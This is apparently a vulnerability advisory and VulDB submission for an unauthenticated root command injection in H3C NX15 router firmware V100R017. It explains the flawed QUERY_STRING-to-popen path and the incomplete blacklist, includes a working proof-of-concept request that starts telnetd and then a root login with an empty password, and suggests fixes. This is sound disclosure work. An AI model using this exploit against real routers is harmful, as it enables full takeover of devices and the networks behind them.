# [CVE-TBD] H3C NX15 V100R017 Unauthenticated OS Command Injection (CWE-78)

## VulDB Submission Fields

- Vendor: H3C
- Product: NX15
- Version or Commit: V100R017
- Vulnerability: OS Command Injection (CWE-78)
- Advisory / Exploit URL: replace this with the URL of this directory after copying it to your public repository
- Description:

```
A command injection vulnerability was discovered in H3C NX15 firmware vV100R017. The FastCGI backend /www/api of the login endpoint /api/login/auth passes the raw HTTP QUERY_STRING to FCGI_RopsLoginCheck(), which formats it into the shell command "echo <QUERY_STRING> | base64 -d | openssl enc -des-cbc -d -K ... -iv ..." with snprintf() and executes it through popen() as root. The only validation, FCGI_CheckStringIfContainsSemicolon(), rejects just the six bytes ';' '|' '$' LF "'" and '`', so '&' '(' ')' '*' '?' and other shell metacharacters pass through, and lighttpd forwards '&' and parentheses to QUERY_STRING unencoded. An unauthenticated attacker on the LAN can therefore execute shell commands as root; for example GET /api/login/auth?x&(telnetd) starts a telnet daemon on TCP port 23, and because the root account in /etc/shadow has an empty password the attacker then logs in as root. Reproduction: send "GET /api/login/auth?x&(telnetd) HTTP/1.1" with "Host: <router>" and then "telnet <router> 23", log in as root with an empty password and run id; uid=0(root) is returned. No authentication token is required for the injection request, and the command runs with the privileges of the FastCGI process, which is root. A different command-injection channel in the same endpoint (POST body to the ubus proxy) was reported as CVE-2025-2725 for versions up to V100R014 (fixed in NX15V100R014L01); the QUERY_STRING to openssl popen() sink described here is a distinct code path and is still reachable in the V100R017 build. Proposed CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H (8.8).
```

---

## Technical Disclosure

# Unauthenticated command injection via the QUERY_STRING of /api/login/auth

## Summary

The login handler of the H3C NX15 web API accepts a "remote operator login" path that decrypts
credentials carried in the HTTP query string. Before decrypting, it builds a shell command
containing the raw query string without quoting it and runs that command with `popen()` while
running as root. The blacklist applied to the query string only covers six shell metacharacters and
misses `&`, `(`, `)` and several others, so a single unauthenticated HTTP request can execute an
arbitrary shell command as root. In the default firmware image the root account has an empty
password hash, so the injected `telnetd` service gives the attacker an interactive root shell.

## Affected Product and Firmware

- Vendor: H3C (New H3C Magic)
- Product: NX15
- Firmware: **V100R017**, image tag `NX15V100R017`, UI build 2025-04-23, kernel
  `4.4.176-svn22943` built 2025-08-01, image SHA-256
  `58e6e95653eb56baa4e382c0ea3eb7e2cc4f6d065aa7b23700698654cf729c53`.
- Web root `www/api` (FastCGI application) SHA-256
  `8d6d9c41614b380a6c95921dccaf1de2f9f48a77d7aefe221268c1531e0ad911`.
- `usr/sbin/lighttpd` SHA-256 `f0791cf270a166098aa8805bc51d3f3490fb6099c2e2763867ab6d24c8bcd9b0`.
- Vendor version status: the H3C consumer download portal for this model
  (`https://www.h3c.com/cn/Service/Document_Software/Software_Download/Consume_product/Catalog/H3C_N/NX15/`)
  currently lists **H3C NX15V100R017L04** as the available firmware, i.e. V100R017 is the current
  release line for the NX15; the L04 build was not tested (image build used here is from 2025).
- Tested in an emulated environment only (QEMU user-mode, MIPS32 little-endian); no physical
  device was used. Other firmware versions were not tested.

## Vulnerability Details and Root Cause

The FastCGI application `/www/api` dispatches on the `PATH_INFO` environment variable set by
lighttpd. Every path beginning with `/login` is handled by `FCIG_LoginProcess()` **before** any
authentication check (in `main()` the `/login`, `/wizard` and `/debug` prefixes are dispatched
ahead of `FCGI_UserAuth()`).

For `/login/auth`, `FCIG_LoginProcess()` reads `QUERY_STRING` and, before parsing the credentials,
calls `FCGI_RopsLoginCheck(QUERY_STRING)`. That function performs one check only:

```c
if ( FCGI_CheckStringIfContainsSemicolon(query_string) ) { /* reply code 21 */ return -1; }
snprintf(cmd, 1024,
         "echo %s | base64 -d | openssl enc -des-cbc -d -K %s -iv %s",
         query_string, "6833632D696E742D72656D6F7465", "1234567890ABCDEF");
fcgi_fp = FCGI_popen(cmd, "r");          /* root shell */
```

`FCGI_CheckStringIfContainsSemicolon()` scans the string byte by byte and:

| byte | action |
|---|---|
| `0x27` `'` | reject immediately |
| `0x60` `` ` `` | reject immediately |
| `0x3b` `;`, `0x7c` `\|`, `0x24` `$`, `0x0a` LF | set a flag, then run an allow-list regex on the whole string (only a JSON object with exactly the fields `password`/`username` is accepted) |
| everything else, including `0x26` `&`, `0x28` `(`, `0x29` `)`, `0x2a` `*`, `0x3f` `?`, `0x2f` `/`, `0x21` `!` | ignored |

If no blocked byte is present the function returns 0 immediately without running the regex, so the
query string is copied into `echo %s` unquoted and handed to `popen()`. Because `echo x&(telnetd)`
is a valid shell command sequence (`echo x` in the background, then the subshell `(telnetd)`),
arbitrary commands execute as root.

lighttpd URL-encodes characters that are not allowed in a URI (`space`, `>`, `<`, `{`, `}`, `"`,
`|`, `\`, ...), but it passes `&`, `(`, `)`, `*`, `?`, `/`, `:`, `@`, `!`, `+`, `,`, `=`, `-`,
`_`, `.`, `~` through unchanged. An attacker can therefore inject command separators and subshells
but cannot use spaces; no-argument commands such as `telnetd`, `reboot`, `halt` are enough. The
default `/etc/shadow` in the image contains `root::0:0:...`, i.e. an empty password, so the
injected `telnetd` immediately yields a root shell over TCP/23.

## Vulnerable Component / Function / Call Chain

| Program | Function | Address | Role |
|---|---|---|---|
| `www/api` | `main` | 0x401d30 | dispatches `/login` prefix before authentication |
| `www/api` | `FCIG_LoginProcess` | 0x403ae4 | reads `QUERY_STRING`, calls the check |
| `www/api` | `FCGI_RopsLoginCheck` | 0x403010 | builds and `popen()`s the command |
| `www/api` | `FCGI_CheckStringIfContainsSemicolon` | 0x407e44 | incomplete blacklist |
| `www/api` | `FCGI_popen` | libfcgi | executes the command as root |

## Authentication Requirements and Attack Conditions

- No authentication is required: the `/login` prefix is dispatched before `FCGI_UserAuth()`, and
  the request needs no `HTTP_AUTHENTICATION` header and no session.
- The web interface listens on the LAN side (the standard H3C Magic deployment); the attacker must
  be able to reach TCP/80 of the router, i.e. be on the LAN or have remote-management enabled.
- The `remoteops` options `remoteops_en` / `remoteops_secretfree` are not present in the shipped
  configuration (`/etc/config/devicemenu` does not exist in the image), so the configuration lookup
  fails and the values keep their initialised defaults (`remoteops_en = 0`, `remoteops_secretfree
  = 1`), which means the vulnerable branch is always taken.

## Proof of Concept and Reproduction

Request (raw HTTP, no authentication header):

```
GET /api/login/auth?x&(telnetd) HTTP/1.1
Host: <router>
Connection: close
```

Then the injected daemon is reachable and, because the root password hash is empty, a root shell is
obtained without any password:

```
$ telnet <router> 23
<hostname> login: root
Password:            (empty)
/ # id
uid=0(root) gid=0(root) groups=0(root)
```

Normal-input comparison: a request such as `GET /api/login/auth?x HTTP/1.1` does not start any
service and returns the normal login error JSON.

## Observed Results and Evidence

- Injecting `GET /api/login/auth?x&(telnetd) HTTP/1.1` created a new `telnetd` process inside the
  emulated device (`/usr/sbin/telnetd`) and TCP/23 became reachable; before the request the port was
  closed.
- Logging in as `root` with an empty password returned `uid=0(root) gid=0(root)
  groups=0(root)` and a `root@` shell prompt.
- The device log `/var/log/fcgi` recorded the query string and the subsequent
  `rops usrname/password error`, confirming that `FCGI_RopsLoginCheck()` ran the injected command
  line.

## Security Impact

An unauthenticated attacker on the LAN can execute arbitrary shell commands as root on the device,
which is a complete compromise of confidentiality, integrity and availability: the attacker can
read or change all configuration (including the administrator password and Wi-Fi keys), install
persistent backdoors, and pivot into the LAN.

## CWE and CVSS Vector

- CWE-78: Improper Neutralization of Special Elements used in an OS Command ('OS Command
  Injection')
- Proposed CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H (8.8)

## Related CVEs / Novelty Analysis

No public CVE, advisory or PoC describes this `QUERY_STRING` -> `popen()` injection in
`FCGI_RopsLoginCheck()`. NVD/CVE.org/VulDB searches for `FCGI_RopsLoginCheck`, `QUERY_STRING`,
`www/api` and the `echo ... | base64 -d | openssl enc -des-cbc` template return no hit.

Related prior work, with the differences that make this a distinct root cause:

- **CVE-2025-2725** (H3C Magic NX15 and siblings up to V100R014, `/api/login/auth` command
  injection). The public analysis of that issue locates the injection in the **POST body** path:
  request body -> `FCGI_UserLogin()` -> `FCGI_UbusCmdCall()` -> `popen("ubus call ...")`. This
  report is about a different input channel and a different sink: the **QUERY_STRING** of the same
  endpoint -> `FCGI_RopsLoginCheck()` -> `popen("echo <QUERY_STRING> | base64 -d | openssl ...")`.
  The body path is protected by the JSON allow-list filter, the query-string path is not protected
  by quoting at all.
- **CVE-2025-3539 / 3540 / 3541 / 3542 / 3543 / 3544 / 3545 / 3546** (wizard endpoints up to
  V100R014). VulDB attributes those to `FCGI_CheckStringIfContainsSemicolon()` and/or
  `FCGI_WizardProtoProcess()`; the same blacklist function is involved here, but its V100R017
  revision was extended to `; | $ LF ' 0x60` while still missing `& ( ) * ? / !`, and in this
  case the string is interpolated into `echo %s` without quotes, which is a different sink from
  the `'%s'`-quoted ubus/lua calls.
- The March 2025 H3C security notice (zhiliao.h3c.com/theme/details/229784) lists
  NX15V100R014 and earlier as affected and NX15V100R014L01 as fixed. The image analysed here is
  **V100R017**, a later build, and is still exploitable, so this finding concerns a remaining
  unauthenticated root command execution path in current firmware.

## Suggested Remediation

- Do not pass request data through a shell. Replace the `popen("echo %s | base64 -d | openssl ...")`
  pipeline with an in-process base64/DES implementation or an `exec*()` call with fixed arguments.
- If a shell is unavoidable, quote the variable and validate it with an allow-list (for example
  base64 characters only) before use.
- Give the web/FastCGI process an unprivileged account, and set a non-empty root password in
  `/etc/shadow`.

## Disclosure Status

- Reported to the vendor: yes (team-coordinated disclosure).
- Public: no.
